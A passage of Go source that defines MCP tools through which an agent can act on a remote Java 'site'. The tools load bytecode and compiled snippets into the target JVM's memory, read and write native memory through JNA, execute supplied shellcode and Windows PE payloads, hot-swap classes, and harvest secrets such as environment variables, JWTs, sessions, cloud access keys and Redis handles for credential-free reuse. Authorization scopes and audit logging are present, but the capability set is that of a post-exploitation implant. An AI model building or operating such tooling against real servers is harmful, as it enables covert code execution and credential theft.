	ClassBytesB64     string               `json:"class_bytes_b64,omitempty" jsonschema:"Base64-encoded JVM .class bytes (max 2 MiB; auto-chunked above 512 KiB)"`
	ClassBytesHex     string               `json:"class_bytes_hex,omitempty" jsonschema:"Hex-encoded JVM .class bytes (max 2 MiB; auto-chunked above 512 KiB)"`
	ArtifactID        string               `json:"artifact_id,omitempty" jsonschema:"Optional cached snippet artifact ID returned by run_java_snippet"`
	ArtifactClassName string               `json:"artifact_class_name,omitempty" jsonschema:"Optional class name inside artifact_id when multi-class"`
	ClassName         string               `json:"class_name,omitempty" jsonschema:"Optional fully-qualified class name; inferred from classfile when omitted"`
	Method            string               `json:"method,omitempty" jsonschema:"Method name to invoke (defaults to run)"`
	Args              string               `json:"args,omitempty" jsonschema:"Newline-separated string arguments converted to the target method parameter types"`
	Parent            *javaexec.ParentSpec `json:"parent,omitempty" jsonschema:"Structured parent ClassLoader specification (tccl, system, jdk_only, jar, jars, or loader)"`
	ParentKind        string               `json:"parent_kind,omitempty" jsonschema:"Parent ClassLoader policy: tccl (default), system, jdk_only, jar, jars, or loader"`
	ParentJarID       string               `json:"parent_jar_id,omitempty" jsonschema:"Parent JAR handle ID (or comma-separated IDs) when parent_kind is jar or jars"`
	ParentJarIDs      []string             `json:"parent_jar_ids,omitempty" jsonschema:"Parent JAR handle IDs when parent_kind is jar or jars"`
	ParentLoaderID    string               `json:"parent_loader_id,omitempty" jsonschema:"Target ClassLoader ID when parent_kind is loader"`
	TimeoutMS         uint32               `json:"timeout_ms,omitempty" jsonschema:"Execution timeout in milliseconds (default 30000, max 180000)"`
}

type runJavaSnippetArgs struct {
	SiteID               string               `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:manage authorization)"`
	Template             string               `json:"template,omitempty" jsonschema:"Snippet mode: auto (default), body, or class"`
	Mode                 string               `json:"mode,omitempty" jsonschema:"Alias of template: auto (default), body, or class"`
	Source               string               `json:"source,omitempty" jsonschema:"Java snippet source or full compilation unit"`
	SourceName           string               `json:"source_name,omitempty" jsonschema:"Optional .java filename hint for class mode"`
	ClassName            string               `json:"class_name,omitempty" jsonschema:"Optional primary FQCN hint for class mode"`
	Imports              []string             `json:"imports,omitempty" jsonschema:"Optional Java import lines for body mode"`
	Body                 string               `json:"body,omitempty" jsonschema:"Java method body returning a String or printing via out/println in body mode"`
	Method               string               `json:"method,omitempty" jsonschema:"Optional entry method name to invoke (defaults to auto detection)"`
	Args                 []string             `json:"args,omitempty" jsonschema:"Optional String[] args injected into static args field"`
	Params               map[string]string    `json:"params,omitempty" jsonschema:"Optional Map<String,String> params injected into static params field"`
	Parent               *javaexec.ParentSpec `json:"parent,omitempty" jsonschema:"Structured parent ClassLoader specification (tccl, system, jdk_only, jar, jars, loader, or object)"`
	ParentKind           string               `json:"parent_kind,omitempty" jsonschema:"Parent ClassLoader policy: tccl (default), system, jdk_only, jar, jars, loader, or object"`
	ParentJarID          string               `json:"parent_jar_id,omitempty" jsonschema:"Parent JAR handle ID (or comma-separated IDs) when parent_kind is jar or jars"`
	ParentJarIDs         []string             `json:"parent_jar_ids,omitempty" jsonschema:"Parent JAR handle IDs when parent_kind is jar or jars"`
	ParentLoaderID       string               `json:"parent_loader_id,omitempty" jsonschema:"Target ClassLoader ID when parent_kind is loader"`
	ObjectHandle         string               `json:"object_handle,omitempty" jsonschema:"Optional WeakReference object handle (obj_<id>) issued by search_java_objects"`
	ClasspathJarB64      string               `json:"classpath_jar_b64,omitempty" jsonschema:"Optional base64-encoded compile-time classpath JAR"`
	TargetRelease        int                  `json:"target_release,omitempty" jsonschema:"Optional bytecode target release (5, 6, 7, 8, 11, 17, 21); auto-aligned to target JVM when omitted"`
	AllowDefaultToString *bool                `json:"allow_default_to_string,omitempty" jsonschema:"Allow class mode snippets that do not override Object.toString()"`
	AutoStub             *bool                `json:"auto_stub,omitempty" jsonschema:"Automatically fetch missing remote class signatures and synthesize ECJ stub JARs (default true)"`
	CompileOnly          bool                 `json:"compile_only,omitempty" jsonschema:"When true, compile locally with ECJ and cache the artifact without executing on the target"`
	TimeoutMS            uint32               `json:"timeout_ms,omitempty" jsonschema:"Execution timeout in milliseconds (default 10000, max 60000)"`
}

type listJavaScriptPluginsArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:read authorization)"`
	Query  string `json:"query,omitempty" jsonschema:"Optional substring filter across plugin ID, name, and description"`
}

type runJavaScriptPluginArgs struct {
	SiteID         string               `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:manage authorization)"`
	PluginID       string               `json:"plugin_id" jsonschema:"Saved SQLite Java scripted plugin ID"`
	Params         map[string]string    `json:"params,omitempty" jsonschema:"Optional parameter values validated against plugin args_schema"`
	Args           []string             `json:"args,omitempty" jsonschema:"Optional String[] arguments passed to snippet static args field"`
	Method         string               `json:"method,omitempty" jsonschema:"Optional entry method override"`
	Parent         *javaexec.ParentSpec `json:"parent,omitempty" jsonschema:"Optional parent ClassLoader override"`
	ParentKind     string               `json:"parent_kind,omitempty" jsonschema:"Optional flat parent ClassLoader kind override"`
	ParentJarID    string               `json:"parent_jar_id,omitempty" jsonschema:"Optional parent JAR handle ID override"`
	ParentJarIDs   []string             `json:"parent_jar_ids,omitempty" jsonschema:"Optional parent JAR handle IDs override"`
	ParentLoaderID string               `json:"parent_loader_id,omitempty" jsonschema:"Optional parent ClassLoader ID override"`
	TargetRelease  int                  `json:"target_release,omitempty" jsonschema:"Optional bytecode target release override"`
	ObjectHandle   string               `json:"object_handle,omitempty" jsonschema:"Optional WeakReference object handle (obj_<id>) bound to static target"`
	TimeoutMS      uint32               `json:"timeout_ms,omitempty" jsonschema:"Execution timeout in milliseconds"`
}

func mergeMCPParentSpec(nested *javaexec.ParentSpec, kind, jarID string, jarIDs []string, loaderID string) *javaexec.ParentSpec {
	var spec javaexec.ParentSpec
	hasAny := false
	if nested != nil {
		spec = *nested
		if len(nested.JarIDs) > 0 {
			spec.JarIDs = append([]string(nil), nested.JarIDs...)
		}
		hasAny = true
	}
	if strings.TrimSpace(kind) != "" {
		spec.Kind = strings.TrimSpace(kind)
		hasAny = true
	}
	if strings.TrimSpace(jarID) != "" {
		spec.JarID = strings.TrimSpace(jarID)
		hasAny = true
	}
	if len(jarIDs) > 0 {
		spec.JarIDs = append(spec.JarIDs, jarIDs...)
		hasAny = true
	}
	if strings.TrimSpace(loaderID) != "" {
		spec.LoaderID = strings.TrimSpace(loaderID)
		hasAny = true
	}
	if !hasAny {
		return nil
	}
	if strings.TrimSpace(spec.Kind) == "" {
		switch {
		case strings.TrimSpace(spec.LoaderID) != "":
			spec.Kind = "loader"
		case len(spec.JarIDs) > 1:
			spec.Kind = "jars"
		case len(spec.JarIDs) == 1 || strings.TrimSpace(spec.JarID) != "":
			spec.Kind = "jar"
		}
	}
	return &spec
}

type manageJavaJNAToolArgs struct {
	SiteID      string         `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:manage authorization)"`
	Action      string         `json:"action" jsonschema:"Action: status, install, uninstall, bridge_has, bridge_describe, bridge_acquire, bridge_invoke, bridge_release, or bridge_status"`
	StagingPath string         `json:"staging_path,omitempty" jsonschema:"Optional writable non-noexec target directory for jnidispatch extraction"`
	Force       bool           `json:"force,omitempty" jsonschema:"Force uninstall even if consumer leases are active"`
	ToolID      string         `json:"tool_id,omitempty" jsonschema:"Tool provider ID (default jna)"`
	ConsumerID  string         `json:"consumer_id,omitempty" jsonschema:"Consumer plugin ID for bridge_acquire"`
	LeaseID     string         `json:"lease_id,omitempty" jsonschema:"Lease ID for bridge_invoke / bridge_release"`
	ToolAction  string         `json:"tool_action,omitempty" jsonschema:"Sub-action for bridge_invoke"`
	CallArgs    map[string]any `json:"call_args,omitempty" jsonschema:"Sub-arguments for bridge_invoke"`
}

type invokeJavaNativeArgs struct {
	SiteID           string               `json:"site_id" jsonschema:"Target Java site ID (requires native:execute authorization)"`
	Action           string               `json:"action" jsonschema:"Action: call_once, load_library, get_function, invoke, alloc, alloc_string, read_memory, write_memory, read_string, write_string, free, release_library, or list_handles"`
	Library          string               `json:"library,omitempty" jsonschema:"Library name (e.g. c, libc, kernel32, msvcrt, process) or absolute path"`
	LibID            string               `json:"lib_id,omitempty" jsonschema:"Loaded library handle ID"`
	Symbol           string               `json:"symbol,omitempty" jsonschema:"Exported C symbol name"`
	CallFlags        int                  `json:"call_flags,omitempty" jsonschema:"Optional JNA call flags"`
	FnID             string               `json:"fn_id,omitempty" jsonschema:"Resolved function handle ID"`
	ReturnType       string               `json:"return_type,omitempty" jsonschema:"void, int8, uint8, int16, uint16, int32, uint32, int64, uint64, float, double, bool, string, wide_string, bytes, or pointer"`
	ReturnLength     int                  `json:"return_length,omitempty" jsonschema:"Byte length when return_type is bytes"`
	Args             []app.JavaJNAArgSpec `json:"args,omitempty" jsonschema:"Typed native call arguments (supports out_buffer and out_string with size for call_once)"`
	CaptureLastError bool                 `json:"capture_last_error,omitempty" jsonschema:"Capture Native.getLastError() after invoke"`
	AutoInstall      *bool                `json:"auto_install,omitempty" jsonschema:"Auto-install JNA runtime on demand during call_once (default true)"`
	StagingPath      string               `json:"staging_path,omitempty" jsonschema:"Optional staging directory for JNA auto_install in call_once (checked against allowed_roots)"`
	Size             int64                `json:"size,omitempty" jsonschema:"Allocation size in bytes (max 16 MiB single / 64 MiB host)"`
	Wide             bool                 `json:"wide,omitempty" jsonschema:"Use wide UTF-16 string encoding"`
	Value            string               `json:"value,omitempty" jsonschema:"String value for alloc_string / write_string"`
	HandleID         string               `json:"handle_id,omitempty" jsonschema:"Memory or string handle ID"`
	MemID            string               `json:"mem_id,omitempty" jsonschema:"Memory handle ID"`
	StrID            string               `json:"str_id,omitempty" jsonschema:"String handle ID"`
	Address          string               `json:"address,omitempty" jsonschema:"Raw hex pointer address"`
	Offset           int64                `json:"offset,omitempty" jsonschema:"Byte offset within buffer"`
	Length           int                  `json:"length,omitempty" jsonschema:"Byte length for read_memory"`
	DataB64          string               `json:"data_b64,omitempty" jsonschema:"Base64 bytes for write_memory"`
	Hex              string               `json:"hex,omitempty" jsonschema:"Hex bytes for write_memory"`
}

type loadJavaJARArgs struct {
	SiteID         string               `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:manage authorization)"`
	Action         string               `json:"action,omitempty" jsonschema:"load_disk, load_memory, assemble_begin, assemble_append, assemble_commit, or assemble_abort"`
	Path           string               `json:"path,omitempty" jsonschema:"Target filesystem JAR path for load_disk (checked against allowed_roots)"`
	JarBytesB64    string               `json:"jar_bytes_b64,omitempty" jsonschema:"Base64-encoded JAR bytes for load_memory (auto-chunked > 256 KiB, max 16 MiB)"`
	ArtifactID     string               `json:"artifact_id,omitempty" jsonschema:"Cached multi-class snippet artifact ID to load as memory JAR"`
	Label          string               `json:"label,omitempty" jsonschema:"Optional display label for the JAR handle"`
	Parent         *javaexec.ParentSpec `json:"parent,omitempty" jsonschema:"Structured parent ClassLoader specification (jdk_only, target_tccl, target_system, jar, jars, or loader)"`
	ParentKind     string               `json:"parent_kind,omitempty" jsonschema:"Parent ClassLoader: jdk_only (default), target_tccl, tccl, target_system, system, jar, jars, or loader"`
	ParentJarID    string               `json:"parent_jar_id,omitempty" jsonschema:"Parent JAR handle ID (or comma-separated IDs) when parent_kind is jar or jars"`
	ParentJarIDs   []string             `json:"parent_jar_ids,omitempty" jsonschema:"Parent JAR handle IDs when parent_kind is jar or jars"`
	ParentLoaderID string               `json:"parent_loader_id,omitempty" jsonschema:"Target ClassLoader ID when parent_kind is loader"`
	UploadID       string               `json:"upload_id,omitempty" jsonschema:"Upload session ID for chunked assembly"`
	TotalBytes     int                  `json:"total_bytes,omitempty" jsonschema:"Total byte count for assemble_begin"`
	SHA256         string               `json:"sha256,omitempty" jsonschema:"Optional expected SHA-256 hex digest"`
	ChunkB64       string               `json:"chunk_b64,omitempty" jsonschema:"Base64 chunk bytes for assemble_append"`
	TimeoutMS      uint32               `json:"timeout_ms,omitempty" jsonschema:"Timeout in milliseconds"`
}

type invokeJavaJARArgs struct {
	SiteID     string   `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:manage authorization)"`
	Action     string   `json:"action,omitempty" jsonschema:"invoke (default) or run_main"`
	JarID      string   `json:"jar_id" jsonschema:"Loaded JAR handle ID"`
	ClassName  string   `json:"class_name,omitempty" jsonschema:"Target class FQCN (defaults to manifest Main-Class for run_main)"`
	Method     string   `json:"method,omitempty" jsonschema:"Method name for invoke"`
	Args       string   `json:"args,omitempty" jsonschema:"Newline-separated string arguments"`
	InvokeArgs []string `json:"invoke_args,omitempty" jsonschema:"Explicit array of string arguments"`
	TimeoutMS  uint32   `json:"timeout_ms,omitempty" jsonschema:"Execution timeout in milliseconds (default 10000, max 60000)"`
}

type unloadJavaJARArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:manage authorization)"`
	JarID  string `json:"jar_id" jsonschema:"Loaded JAR handle ID to unload"`
	Force  bool   `json:"force,omitempty" jsonschema:"Force unload even if child JARs depend on it"`
}

type executeNativeShellcodeArgs struct {
	SiteID           string `json:"site_id" jsonschema:"Target Java site ID (requires native:execute authorization)"`
	PayloadB64       string `json:"payload_b64,omitempty" jsonschema:"Base64 shellcode bytes (max 256 KiB inline)"`
	PayloadHex       string `json:"payload_hex,omitempty" jsonschema:"Hex shellcode bytes (max 256 KiB inline)"`
	PayloadPath      string `json:"payload_path,omitempty" jsonschema:"Target filesystem shellcode path (max 16 MiB, checked against allowed_roots)"`
	DeclaredOS       string `json:"declared_os" jsonschema:"Declared payload OS: linux, darwin, or windows"`
	DeclaredArch     string `json:"declared_arch" jsonschema:"Declared payload arch: x86_64, aarch64, or x86"`
	DeclaredBits     string `json:"declared_bits" jsonschema:"Declared payload bitness: 64 or 32"`
	EntryOffset      int    `json:"entry_offset,omitempty" jsonschema:"Entry offset within payload"`
	ArgText          string `json:"arg_text,omitempty" jsonschema:"Optional argument text passed to shellcode"`
	ExecutionMode    string `json:"execution_mode,omitempty" jsonschema:"helper (isolated process, default) or in_process (JNA inside target JVM)"`
	ConfirmInProcess bool   `json:"confirm_in_process,omitempty" jsonschema:"Required explicit confirmation when execution_mode is in_process"`
	StagingPath      string `json:"staging_path,omitempty" jsonschema:"Optional writable non-noexec staging directory (checked against allowed_roots)"`
	TimeoutMS        uint32 `json:"timeout_ms,omitempty" jsonschema:"Timeout in milliseconds (default 10000, max 60000)"`
}

type executeNativePEArgs struct {
	SiteID      string `json:"site_id" jsonschema:"Target Java site ID (requires native:execute authorization)"`
	PayloadB64  string `json:"payload_b64,omitempty" jsonschema:"Base64 Windows PE (.exe/.dll) bytes (max 256 KiB inline)"`
	PayloadHex  string `json:"payload_hex,omitempty" jsonschema:"Hex Windows PE bytes (max 256 KiB inline)"`
	PayloadPath string `json:"payload_path,omitempty" jsonschema:"Target filesystem PE path (max 16 MiB, checked against allowed_roots)"`
	ExportName  string `json:"export_name,omitempty" jsonschema:"Optional DLL export function name to invoke after DllMain"`
	StagingPath string `json:"staging_path,omitempty" jsonschema:"Optional writable non-noexec staging directory (checked against allowed_roots)"`
	TimeoutMS   uint32 `json:"timeout_ms,omitempty" jsonschema:"Timeout in milliseconds (default 10000, max 60000)"`
}

type inspectJavaInstrumentationArgs struct {
	SiteID      string `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:read authorization)"`
	StagingPath string `json:"staging_path,omitempty" jsonschema:"Optional target staging directory path hint checked against allowed_roots"`
}

type manageJavaInstrumentationArgs struct {
	SiteID             string   `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:manage authorization)"`
	Action             string   `json:"action" jsonschema:"Instrumentation action: bootstrap, jpms_open, hotswap (or redefine), transformers_list, or transformers_remove"`
	Channel            string   `json:"channel,omitempty" jsonschema:"Bootstrap channel: auto (default), attach, or jvmti_jna"`
	StagingPath        string   `json:"staging_path,omitempty" jsonschema:"Optional staging directory path for bootstrap Agent JAR (checked against allowed_roots)"`
	Module             string   `json:"module,omitempty" jsonschema:"Target JPMS module name for jpms_open (e.g. java.base)"`
	Package            string   `json:"package,omitempty" jsonschema:"Target JPMS package name for jpms_open (e.g. java.lang)"`
	Packages           []string `json:"packages,omitempty" jsonschema:"Optional list of JPMS packages to open for jpms_open"`
	TargetClass        string   `json:"target_class,omitempty" jsonschema:"Optional target class FQCN whose module is opened in jpms_open"`
	ClassName          string   `json:"class_name,omitempty" jsonschema:"Target class FQCN for hotswap or transformer class name for transformers_remove"`
	Name               string   `json:"name,omitempty" jsonschema:"Optional transformer component name for transformers_remove"`
	LoaderID           string   `json:"loader_id,omitempty" jsonschema:"Optional ClassLoader ID disambiguator for hotswap"`
	ClassBytesB64      string   `json:"class_bytes_b64,omitempty" jsonschema:"Base64-encoded replacement .class bytes for hotswap"`
	ClassBytesHex      string   `json:"class_bytes_hex,omitempty" jsonschema:"Hex-encoded replacement .class bytes for hotswap"`
	ArtifactID         string   `json:"artifact_id,omitempty" jsonschema:"Cached snippet artifact ID containing compiled replacement .class bytes for hotswap"`
	TransformerHash    string   `json:"transformer_hash,omitempty" jsonschema:"Optional identity hash of the ClassFileTransformer to remove"`
	RetransformClasses []string `json:"retransform_classes,omitempty" jsonschema:"Optional class FQCNs to retransform after removing a ClassFileTransformer"`
	Force              bool     `json:"force,omitempty" jsonschema:"Force transformer removal when applicable"`
	TimeoutMS          uint32   `json:"timeout_ms,omitempty" jsonschema:"Execution timeout in milliseconds (default 30000, max 180000)"`
}

type harvestJavaSecretsArgs struct {
	SiteID     string   `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:read authorization)"`
	Categories []string `json:"categories,omitempty" jsonschema:"Optional categories to scan: env, config_center, jwt, session, cloud_aksk, redis (defaults to all)"`
	MaxItems   int      `json:"max_items,omitempty" jsonschema:"Maximum secret items to return (default 500, max 2000)"`
	Filter     string   `json:"filter,omitempty" jsonschema:"Optional case-insensitive substring filter across secret keys, values, and sources"`
	TimeoutMS  uint32   `json:"timeout_ms,omitempty" jsonschema:"Scan timeout in milliseconds (default 25000, max 180000)"`
}

type javaRedisExecArgs struct {
	SiteID        string   `json:"site_id" jsonschema:"Target Java site ID"`
	RedisHandleID string   `json:"redis_handle_id,omitempty" jsonschema:"Optional live Redis handle ID discovered by harvest_java_secrets for credential-free reuse"`
	Host          string   `json:"host,omitempty" jsonschema:"Redis host when redis_handle_id is omitted (default 127.0.0.1)"`
	Port          int      `json:"port,omitempty" jsonschema:"Redis port when redis_handle_id is omitted (default 6379)"`
	Username      string   `json:"username,omitempty" jsonschema:"Optional Redis ACL username for direct RESP2 socket connection"`
	Password      string   `json:"password,omitempty" jsonschema:"Optional Redis password for direct RESP2 socket connection"`
	Database      int      `json:"database,omitempty" jsonschema:"Redis logical database index (default 0)"`
	SSL           bool     `json:"ssl,omitempty" jsonschema:"Use TLS/SSL for direct RESP2 socket connection"`
	Command       string   `json:"command" jsonschema:"Redis command name or command line (read-only allowlist enforced by inspect_java_redis)"`
	Args          []string `json:"args,omitempty" jsonschema:"Optional explicit Redis command arguments"`
	TimeoutMS     uint32   `json:"timeout_ms,omitempty" jsonschema:"Command timeout in milliseconds (default 5000, max 30000)"`
}

var allowedJNABridgeToolActions = map[string]bool{
	"status":          true,
	"list_handles":    true,
	"load_library":    true,
	"get_function":    true,
	"invoke":          true,
	"alloc":           true,
	"alloc_string":    true,
	"read_memory":     true,
	"write_memory":    true,
	"read_string":     true,
	"write_string":    true,
	"free":            true,
	"release_library": true,
}

func checkJavaExecMCPAllowedRoots(candidate string, allowedRoots []string) error {
	if len(allowedRoots) == 0 {
		return nil
	}
	if err := javaexec.CheckAllowedRoots(candidate, allowedRoots); err != nil {
		return err
	}
	hasUNCRoot := slices.ContainsFunc(allowedRoots, func(r string) bool {
		trimmed := strings.TrimSpace(r)
		return strings.HasPrefix(trimmed, `\\`)
	})
	if !hasUNCRoot {
		if err := fsmanager.CheckAllowedRoots(candidate, allowedRoots); err != nil {
			return &javaexec.Error{Code: "path_not_allowed", Message: "path outside allowed_roots: " + err.Error()}
		}
	}
	return nil
}

func (s *Server) javaCodeExecTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"inspect_java_code_exec",
			"Probe a Java target JVM for code execution metadata, inspect loaded JAR handles/classes/resources, or probe the isolated native helper. Requires codeexec:read authorization.",
			"java_code_exec",
			app.ScopeCodeExecRead,
			[]string{"java.code_exec.probe", "mcp.inspect_java_code_exec"},
			func(ctx context.Context, req *mcp.CallToolRequest, args inspectJavaCodeExecArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				staging := strings.TrimSpace(args.StagingPath)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "inspect_java_code_exec", args.SiteID, staging, app.ScopeCodeExecRead)
				if denied != nil {
					return denied, nil, nil
				}
				if staging != "" && len(allowedRoots) > 0 {
					if err := checkJavaExecMCPAllowedRoots(staging, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.inspect_java_code_exec", args.SiteID, staging, "path_not_allowed", &store.ActivityDetails{
							Summary:    "MCP staging_path denied outside allowed_roots",
							TargetPath: staging,
							Params:     map[string]any{"staging_path": staging},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeCodeExecRead, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
						})
						return errToolResult(err), nil, nil
					}
				}
				act := strings.ToLower(strings.TrimSpace(args.Action))
				var resp any
				var err error
				switch act {
				case "jar_list", "list_jars":
					resp, err = s.app.InspectJavaJAR(ctx, actor, args.SiteID, app.JavaJARInspectInput{Action: "list_jars"})
				case "jar_classes", "list_classes":
					resp, err = s.app.InspectJavaJAR(ctx, actor, args.SiteID, app.JavaJARInspectInput{
						Action: "list_classes", JarID: args.JarID, Offset: args.Offset, Limit: args.Limit, Query: args.Query, IncludeResources: args.IncludeResources,
					})
				case "jar_describe", "describe":
					resp, err = s.app.InspectJavaJAR(ctx, actor, args.SiteID, app.JavaJARInspectInput{
						Action: "describe", JarID: args.JarID, ClassName: args.ClassName, ResourceName: args.ResourceName,
					})
				case "native_probe":
					resp, err = s.app.ProbeNativeLoader(ctx, actor, args.SiteID, app.JavaNativeProbeInput{StagingPath: staging, VerifyHelper: args.VerifyHelper})
				default:
					resp, err = s.app.ProbeJavaCodeExec(ctx, actor, args.SiteID, staging)
				}
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"run_java_bytecode",
			"Load JVM .class bytecode purely in memory (java.bytecode v1.1.0, up to 2 MiB with automatic chunked assembly above 512 KiB) and invoke a method on a Java target with selectable parent ClassLoader and structured exception stack traces. Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{"java.code_exec.bytecode", "mcp.run_java_bytecode"},
			func(ctx context.Context, req *mcp.CallToolRequest, args runJavaBytecodeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				target := strings.TrimSpace(args.ClassName)
				if target == "" {
					target = strings.TrimSpace(args.ArtifactID)
				}
				if _, denied := s.authorizePluginTool(ctx, actor, "run_java_bytecode", args.SiteID, target, app.ScopeCodeExecManage); denied != nil {
					return denied, nil, nil
				}
				parent := mergeMCPParentSpec(args.Parent, args.ParentKind, args.ParentJarID, args.ParentJarIDs, args.ParentLoaderID)
				resp, err := s.app.RunJavaBytecode(ctx, actor, args.SiteID, app.JavaBytecodeRunInput{
					ClassBytesB64:     args.ClassBytesB64,
					ClassBytesHex:     args.ClassBytesHex,
					ArtifactID:        args.ArtifactID,
					ArtifactClassName: args.ArtifactClassName,
					ClassName:         args.ClassName,
					Method:            args.Method,
					Args:              args.Args,
					Parent:            parent,
					TimeoutMS:         args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"run_java_snippet",
			"Compile Java source locally via Eclipse ECJ (auto-aligning bytecode target_release to the target JVM) and optionally run an entry method (auto-detected or specified via method) on a daemon worker thread in memory on a Java target (java.snippet v1.0.0). Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{"java.code_exec.snippet.run", "mcp.run_java_snippet"},
			func(ctx context.Context, req *mcp.CallToolRequest, args runJavaSnippetArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "run_java_snippet", args.SiteID, strings.TrimSpace(args.ClassName), app.ScopeCodeExecManage); denied != nil {
					return denied, nil, nil
				}
				parent := mergeMCPParentSpec(args.Parent, args.ParentKind, args.ParentJarID, args.ParentJarIDs, args.ParentLoaderID)
				if args.CompileOnly {
					resp, err := s.app.CompileJavaSnippet(ctx, actor, args.SiteID, app.JavaSnippetCompileInput{
						Template:        args.Template,
						Mode:            args.Mode,
						Source:          args.Source,
						SourceName:      args.SourceName,
						ClassName:       args.ClassName,
						Imports:         args.Imports,
						Body:            args.Body,
						TargetRelease:   args.TargetRelease,
						ClasspathJarB64: args.ClasspathJarB64,
						Parent:          parent,
						AutoStub:        args.AutoStub,
					})
					if err != nil {
						if errors.Is(err, store.ErrNotFound) {
							return errToolResult(app.ErrAccessDenied), nil, nil
						}
						return errToolResult(err), nil, nil
					}
					return nil, toMap(resp), nil
				}
				runInput := app.JavaSnippetRunInput{
					Template:        args.Template,
					Mode:            args.Mode,
					Source:          args.Source,
					SourceName:      args.SourceName,
					ClassName:       args.ClassName,
					Imports:         args.Imports,
					Body:            args.Body,
					Method:          args.Method,
					Args:            args.Args,
					Params:          args.Params,
					Parent:          parent,
					TargetRelease:   args.TargetRelease,
					ClasspathJarB64: args.ClasspathJarB64,
					ObjectHandle:    args.ObjectHandle,
					AutoStub:        args.AutoStub,
					TimeoutMS:       args.TimeoutMS,
				}
				if args.AllowDefaultToString != nil {
					if *args.AllowDefaultToString {
						runInput.AllowDefaultToString = true
					} else {
						runInput.DisallowDefaultToString = true
					}
				}
				resp, err := s.app.RunJavaSnippet(ctx, actor, args.SiteID, runInput)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"manage_java_jna_tool",
			"Install, inspect, or uninstall the slimmed JNA 5.13.0 runtime provider (java.jna v1.0.0) and manage cross-plugin tools bridge leases. Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{"java.code_exec.jna_runtime", "mcp.manage_java_jna_tool"},
			func(ctx context.Context, req *mcp.CallToolRequest, args manageJavaJNAToolArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				staging := strings.TrimSpace(args.StagingPath)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "manage_java_jna_tool", args.SiteID, staging, app.ScopeCodeExecManage)
				if denied != nil {
					return denied, nil, nil
				}
				if staging != "" && len(allowedRoots) > 0 {
					if err := checkJavaExecMCPAllowedRoots(staging, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.manage_java_jna_tool", args.SiteID, staging, "path_not_allowed", &store.ActivityDetails{
							Summary:    "MCP JNA staging_path denied outside allowed_roots",
							TargetPath: staging,
							Params:     map[string]any{"staging_path": staging},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeCodeExecManage, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
							HighRisk:   true,
						})
						return errToolResult(err), nil, nil
					}
				}
				if strings.EqualFold(strings.TrimSpace(args.Action), "bridge_invoke") {
					toolAct := strings.ToLower(strings.TrimSpace(args.ToolAction))
					if !allowedJNABridgeToolActions[toolAct] {
						return errToolResult(&javaexec.Error{
							Code:    "invalid_input",
							Message: fmt.Sprintf("unsupported or restricted bridge_invoke tool_action %q", args.ToolAction),
						}), nil, nil
					}
					if toolAct != "status" && toolAct != "list_handles" {
						if denied := s.authorizeJavaJNABridgeInvoke(ctx, actor, args.SiteID, toolAct); denied != nil {
							return denied, nil, nil
						}
					}
					if args.CallArgs != nil {
						for _, key := range []string{"library", "name", "staging_dir", "path"} {
							raw, ok := args.CallArgs[key]
							if !ok || raw == nil {
								continue
							}
							candidate, ok := raw.(string)
							if !ok {
								return errToolResult(&javaexec.Error{
									Code:    "invalid_input",
									Message: fmt.Sprintf("call_args.%s must be a string", key),
								}), nil, nil
							}
							candidate = strings.TrimSpace(candidate)
							if candidate == "" || len(allowedRoots) == 0 {
								continue
							}
							pathLike := key == "staging_dir" || key == "path" || javaexec.IsSharedLibraryOrPathLike(candidate)
							if !pathLike {
								continue
							}
							if err := checkJavaExecMCPAllowedRoots(candidate, allowedRoots); err != nil {
								reqScope := app.ScopeNativeExecute
								if toolAct == "status" || toolAct == "list_handles" {
									reqScope = app.ScopeCodeExecManage
								}
								s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.manage_java_jna_tool", args.SiteID, candidate, "path_not_allowed", &store.ActivityDetails{
